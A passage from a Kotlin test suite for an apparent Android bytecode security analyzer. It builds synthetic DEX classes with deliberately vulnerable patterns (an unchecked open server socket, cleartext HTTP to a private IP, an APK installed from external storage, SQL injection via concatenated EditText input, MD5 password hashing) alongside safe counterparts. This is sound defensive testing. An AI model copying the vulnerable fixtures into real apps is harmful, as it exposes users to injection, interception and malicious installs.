        val isaInit = ImmutableMethodReference("Ljava/net/InetSocketAddress;", "<init>", listOf("Ljava/lang/String;", "I"), "V")
        val urlInit = ImmutableMethodReference("Ljava/net/URL;", "<init>", listOf("Ljava/lang/String;"), "V")
        val urlOpenConn = ImmutableMethodReference("Ljava/net/URL;", "openConnection", emptyList(), "Ljava/net/URLConnection;")
        val sockInitHostPort = ImmutableMethodReference("Ljava/net/Socket;", "<init>", listOf("Ljava/lang/String;", "I"), "V")
        val getExtFilesDir = ImmutableMethodReference("Landroid/content/Context;", "getExternalFilesDir", listOf("Ljava/lang/String;"), "Ljava/io/File;")
        val getFilesDir = ImmutableMethodReference("Landroid/content/Context;", "getFilesDir", emptyList(), "Ljava/io/File;")
        val fileInitChild = ImmutableMethodReference("Ljava/io/File;", "<init>", listOf("Ljava/io/File;", "Ljava/lang/String;"), "V")
        val uriFromFile = ImmutableMethodReference("Landroid/net/Uri;", "fromFile", listOf("Ljava/io/File;"), "Landroid/net/Uri;")
        val intentInitAct = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V")
        val setDataAndType = ImmutableMethodReference("Landroid/content/Intent;", "setDataAndType", listOf("Landroid/net/Uri;", "Ljava/lang/String;"), "Landroid/content/Intent;")
        val startAct = ImmutableMethodReference("Landroid/app/Activity;", "startActivity", listOf("Landroid/content/Intent;"), "V")
        val srvField = ImmutableFieldReference("Lcom/test/LoopbackFieldSrv;", "ss", "Ljava/net/ServerSocket;")

        val posSrvCls = ImmutableClassDef(
            "Lcom/test/OpenSrv;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/OpenSrv;", "listen", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/net/ServerSocket;")),
                            ImmutableInstruction21s(Opcode.CONST_16, 1, 9000),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, srvInitPort),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, srvAccept),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, sockGetIn),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        // Negative ServerSocket 1: verifies remote peer via getInetAddress()
        val checkedSrvCls = ImmutableClassDef(
            "Lcom/test/CheckedSrv;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/CheckedSrv;", "listen", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/net/ServerSocket;")),
                            ImmutableInstruction21s(Opcode.CONST_16, 1, 9000),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, srvInitPort),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, srvAccept),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, sockGetInet),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, sockGetIn),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        // Negative ServerSocket 2: NanoHTTPD pattern (re-loads field `ss` between bind("127.0.0.1") and accept())
        val loopbackFieldSrvCls = ImmutableClassDef(
            "Lcom/test/LoopbackFieldSrv;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null,
            listOf(ImmutableField("Lcom/test/LoopbackFieldSrv;", "ss", "Ljava/net/ServerSocket;", AccessFlags.PUBLIC.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/LoopbackFieldSrv;", "run", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5, // v0..v3 locals, v4=this
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 4, srvField),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/net/InetSocketAddress;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("127.0.0.1")),
                            ImmutableInstruction21s(Opcode.CONST_16, 3, 8080),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 1, 2, 3, 0, 0, isaInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, srvBind),
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 4, srvField),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, srvAccept),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, sockGetIn),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        // Cleartext HTTP & plain Socket: positive non-loopback vs negative https:// and localhost
        val netCls = ImmutableClassDef(
            "Lcom/test/NetClient;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/NetClient;", "badHttp", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/net/URL;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("http://10.0.0.5/api")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, urlInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, urlOpenConn),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/NetClient;", "badSocket", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/net/Socket;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("10.0.0.5")),
                            ImmutableInstruction21s(Opcode.CONST_16, 2, 8080),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 0, 1, 2, 0, 0, sockInitHostPort),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, sockGetOut),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/NetClient;", "safeLoopbackAndHttps", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/net/URL;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("https://api.example.com/v1")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, urlInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, urlOpenConn),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/net/URL;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("http://127.0.0.1:8080/local")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 0, 1, 0, 0, 0, urlInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, urlOpenConn),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )
        // External storage APK install: positive external dir vs negative internal getFilesDir
        val apkInstallCls = ImmutableClassDef(
            "Lcom/test/ApkInstallerAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/ApkInstallerAct;", "badExternalApk", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v4 locals, v5=this
                        listOf(
                            ImmutableInstruction11n(Opcode.CONST_4, 0, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, getExtFilesDir),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("update.apk")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 1, 0, 2, 0, 0, fileInitChild),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, uriFromFile),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("android.intent.action.VIEW")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 3, 0, 0, 0, intentInitAct),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("application/vnd.android.package-archive")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 1, 4, 0, 0, setDataAndType),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 2, 0, 0, 0, startAct),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ApkInstallerAct;", "safeInternalApk", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v4 locals, v5=this
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 5, 0, 0, 0, 0, getFilesDir),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("update.apk")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 1, 0, 2, 0, 0, fileInitChild),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 1, 0, 0, 0, 0, uriFromFile),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 2, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("android.intent.action.VIEW")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 2, 3, 0, 0, 0, intentInitAct),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 4, ImmutableStringReference("application/vnd.android.package-archive")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 2, 1, 4, 0, 0, setDataAndType),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 2, 0, 0, 0, startAct),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val findings = runDeepAnalyzer(buildDexClasses(posSrvCls, checkedSrvCls, loopbackFieldSrvCls, netCls, apkInstallCls))
        assertThat(findings.map { "${it.sourceClass}->${it.sourceMethod}:${it.category}" }).containsExactly(
            "Lcom/test/OpenSrv;->listen:OPEN_SERVER_SOCKET",
            "Lcom/test/NetClient;->badHttp:CLEARTEXT_NETWORK_CONNECTION",
            "Lcom/test/NetClient;->badSocket:CLEARTEXT_NETWORK_CONNECTION",
            "Lcom/test/ApkInstallerAct;->badExternalApk:EXTERNAL_STORAGE_APK_INSTALL"
        )
    }

    @Test
    fun `SQL_INJECTION detects direct and multi-hop EditText to rawQuery while ignoring parameterized selectionArgs and sqlEscapeString`() {
        val tieGetText = ImmutableMethodReference("Lcom/google/android/material/textfield/TextInputEditText;", "getText", emptyList(), "Landroid/text/Editable;")
        val etGetText = ImmutableMethodReference("Landroid/widget/EditText;", "getText", emptyList(), "Landroid/text/Editable;")
        val objToString = ImmutableMethodReference("Ljava/lang/Object;", "toString", emptyList(), "Ljava/lang/String;")
        val sbInit = ImmutableMethodReference("Ljava/lang/StringBuilder;", "<init>", emptyList(), "V")
        val sbAppend = ImmutableMethodReference("Ljava/lang/StringBuilder;", "append", listOf("Ljava/lang/String;"), "Ljava/lang/StringBuilder;")
        val sbToString = ImmutableMethodReference("Ljava/lang/StringBuilder;", "toString", emptyList(), "Ljava/lang/String;")
        val rawQuery = ImmutableMethodReference(
            "Landroid/database/sqlite/SQLiteDatabase;", "rawQuery",
            listOf("Ljava/lang/String;", "[Ljava/lang/String;"), "Landroid/database/Cursor;"
        )
        val sqlEscape = ImmutableMethodReference(
            "Landroid/database/DatabaseUtils;", "sqlEscapeString",
            listOf("Ljava/lang/String;"), "Ljava/lang/String;"
        )
        val helperCheck = ImmutableMethodReference(
            "Lcom/test/SqlAct;", "checkUser",
            listOf("Landroid/database/sqlite/SQLiteDatabase;", "Ljava/lang/String;"), "V"
        )

        val sqlCls = ImmutableClassDef(
            "Lcom/test/SqlAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                // 1. Positive direct: TextInputEditText -> StringBuilder -> rawQuery(sql, null)
                ImmutableMethod(
                    "Lcom/test/SqlAct;", "directSqli",
                    listOf(
                        ImmutableMethodParameter("Landroid/database/sqlite/SQLiteDatabase;", null, null),
                        ImmutableMethodParameter("Lcom/google/android/material/textfield/TextInputEditText;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        7, // v0..v3 locals, v4=this, v5=db, v6=et
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 6, 0, 0, 0, 0, tieGetText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, objToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, sbInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("SELECT * FROM u WHERE name='")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, sbToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 5, 1, 3, 0, 0, rawQuery),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 2. Positive multi-hop: EditText -> checkUser(db, user) -> rawQuery(sql, null)
                ImmutableMethod(
                    "Lcom/test/SqlAct;", "helperSqli",
                    listOf(
                        ImmutableMethodParameter("Landroid/database/sqlite/SQLiteDatabase;", null, null),
                        ImmutableMethodParameter("Landroid/widget/EditText;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5, // v0..v1 locals, v2=this, v3=db, v4=et
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, etGetText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, objToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 2, 3, 0, 0, 0, helperCheck),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/SqlAct;", "checkUser",
                    listOf(
                        ImmutableMethodParameter("Landroid/database/sqlite/SQLiteDatabase;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "V", AccessFlags.PRIVATE.value, null, null,
                    ImmutableMethodImplementation(
                        6, // v0..v2 locals, v3=this, v4=db, v5=user
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, sbInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("SELECT * FROM u WHERE name='")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 1, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 0, 5, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, sbToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 4, 0, 2, 0, 0, rawQuery),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 3. Negative parameterized: rawQuery("SELECT * FROM u WHERE name=?", new String[]{user})
                ImmutableMethod(
                    "Lcom/test/SqlAct;", "safeParameterized",
                    listOf(
                        ImmutableMethodParameter("Landroid/database/sqlite/SQLiteDatabase;", null, null),
                        ImmutableMethodParameter("Landroid/widget/EditText;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        7, // v0..v3 locals, v4=this, v5=db, v6=et
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 6, 0, 0, 0, 0, etGetText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, objToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 1, 1),
                            ImmutableInstruction22c(Opcode.NEW_ARRAY, 1, 1, ImmutableTypeReference("[Ljava/lang/String;")),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction23x(Opcode.APUT_OBJECT, 0, 1, 2),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 3, ImmutableStringReference("SELECT * FROM u WHERE name=?")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 5, 3, 1, 0, 0, rawQuery),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 4. Negative escaped: DatabaseUtils.sqlEscapeString(user) -> rawQuery(sql, null)
                ImmutableMethod(
                    "Lcom/test/SqlAct;", "safeEscaped",
                    listOf(
                        ImmutableMethodParameter("Landroid/database/sqlite/SQLiteDatabase;", null, null),
                        ImmutableMethodParameter("Landroid/widget/EditText;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        7, // v0..v3 locals, v4=this, v5=db, v6=et
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 6, 0, 0, 0, 0, etGetText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, objToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, sqlEscape),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, sbInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("SELECT * FROM u WHERE name=")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, sbToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 5, 1, 3, 0, 0, rawQuery),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val findings = runDeepAnalyzer(buildDexClasses(sqlCls))
        assertThat(findings.map { "${it.sourceMethod}:${it.category}" }).containsExactly(
            "directSqli:SQL_INJECTION",
            "helperSqli:SQL_INJECTION"
        )
    }

    @Test
    fun `WEAK_PASSWORD_HASH, LayoutInputAnalyzer framework semantics, and INSECURE_RANDOM crypto or HTTP auth headers distinguish vulnerable and safe usage`() {
        // 1. LayoutInputAnalyzer uses ONLY Android framework semantics (inputType, password, autofillHints) — never English hint text
        val layoutEvents = listOf(
            AxmlParser.XmlEvent.StartElement(
                "EditText",
                mapOf("id" to "@0x7f080001", "inputType" to "0x81") // textPassword
            ),
            AxmlParser.XmlEvent.StartElement(
                "EditText",
                mapOf("id" to "@0x7f080002", "password" to "true", "inputType" to "0x1")
            ),
            AxmlParser.XmlEvent.StartElement(
                "EditText",
                mapOf("id" to "@0x7f080003", "autofillHints" to "password", "inputType" to "0x1")
            ),
            AxmlParser.XmlEvent.StartElement(
                "EditText",
                mapOf("id" to "@0x7f080004", "hint" to "Password", "inputType" to "0x1") // English hint alone is NOT trusted
            )
        )
        val pwIds = linkedSetOf<Int>()
        LayoutInputAnalyzer.extractFromEvents(events = layoutEvents, out = pwIds)
        assertThat(pwIds).containsExactly(0x7f080001, 0x7f080002, 0x7f080003)

        val findViewById = ImmutableMethodReference("Landroid/app/Activity;", "findViewById", listOf("I"), "Landroid/view/View;")
        val etGetText = ImmutableMethodReference("Landroid/widget/EditText;", "getText", emptyList(), "Landroid/text/Editable;")
        val objToString = ImmutableMethodReference("Ljava/lang/Object;", "toString", emptyList(), "Ljava/lang/String;")
        val strGetBytes = ImmutableMethodReference("Ljava/lang/String;", "getBytes", emptyList(), "[B")
        val mdGetInstance = ImmutableMethodReference("Ljava/security/MessageDigest;", "getInstance", listOf("Ljava/lang/String;"), "Ljava/security/MessageDigest;")
        val mdDigest = ImmutableMethodReference("Ljava/security/MessageDigest;", "digest", listOf("[B"), "[B")
        val randInit = ImmutableMethodReference("Ljava/util/Random;", "<init>", emptyList(), "V")
        val randNextBytes = ImmutableMethodReference("Ljava/util/Random;", "nextBytes", listOf("[B"), "V")
        val randNextInt = ImmutableMethodReference("Ljava/util/Random;", "nextInt", listOf("I"), "I")
        val secRandInit = ImmutableMethodReference("Ljava/security/SecureRandom;", "<init>", emptyList(), "V")
        val secRandNextBytes = ImmutableMethodReference("Ljava/security/SecureRandom;", "nextBytes", listOf("[B"), "V")
        val sksInit = ImmutableMethodReference("Ljavax/crypto/spec/SecretKeySpec;", "<init>", listOf("[B", "Ljava/lang/String;"), "V")
        val charAt = ImmutableMethodReference("Ljava/lang/String;", "charAt", listOf("I"), "C")
        val sbInit = ImmutableMethodReference("Ljava/lang/StringBuilder;", "<init>", emptyList(), "V")
        val sbAppendChar = ImmutableMethodReference("Ljava/lang/StringBuilder;", "append", listOf("C"), "Ljava/lang/StringBuilder;")
        val sbToString = ImmutableMethodReference("Ljava/lang/StringBuilder;", "toString", emptyList(), "Ljava/lang/String;")
        val genTokenRef = ImmutableMethodReference("Lcom/test/CryptoAuthAct;", "genToken", emptyList(), "Ljava/lang/String;")
        val setRequestProp = ImmutableMethodReference(
            "Ljava/net/HttpURLConnection;", "setRequestProperty",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V"
        )
        val putString = ImmutableMethodReference(
            "Landroid/content/SharedPreferences\$Editor;", "putString",
            listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/SharedPreferences\$Editor;"
        )

        val cryptoAuthCls = ImmutableClassDef(
            "Lcom/test/CryptoAuthAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                // 2a. Positive WEAK_PASSWORD_HASH: proven password View -> MD5
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "weakPwMd5", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5, // v0..v3 locals, v4=this
                        listOf(
                            ImmutableInstruction31i(Opcode.CONST, 0, 0x7f080001),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 0, 0, 0, 0, findViewById),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CHECK_CAST, 0, ImmutableTypeReference("Landroid/widget/EditText;")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, etGetText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, objToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, strGetBytes),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("MD5")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 2, 0, 0, 0, 0, mdGetInstance),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, mdDigest),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 2b. Negative WEAK_PASSWORD_HASH: SHA-256 on proven password -> safe
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "strongPwSha256", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction31i(Opcode.CONST, 0, 0x7f080001),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 0, 0, 0, 0, findViewById),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CHECK_CAST, 0, ImmutableTypeReference("Landroid/widget/EditText;")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, etGetText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, objToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, strGetBytes),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("SHA-256")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 2, 0, 0, 0, 0, mdGetInstance),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 2, 1, 0, 0, 0, mdDigest),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // 2c. Negative WEAK_PASSWORD_HASH: MD5 on non-password cache key -> safe
                ImmutableMethod(
                    "Lcom/test/CryptoAuthAct;", "cacheKeyMd5",
                    listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
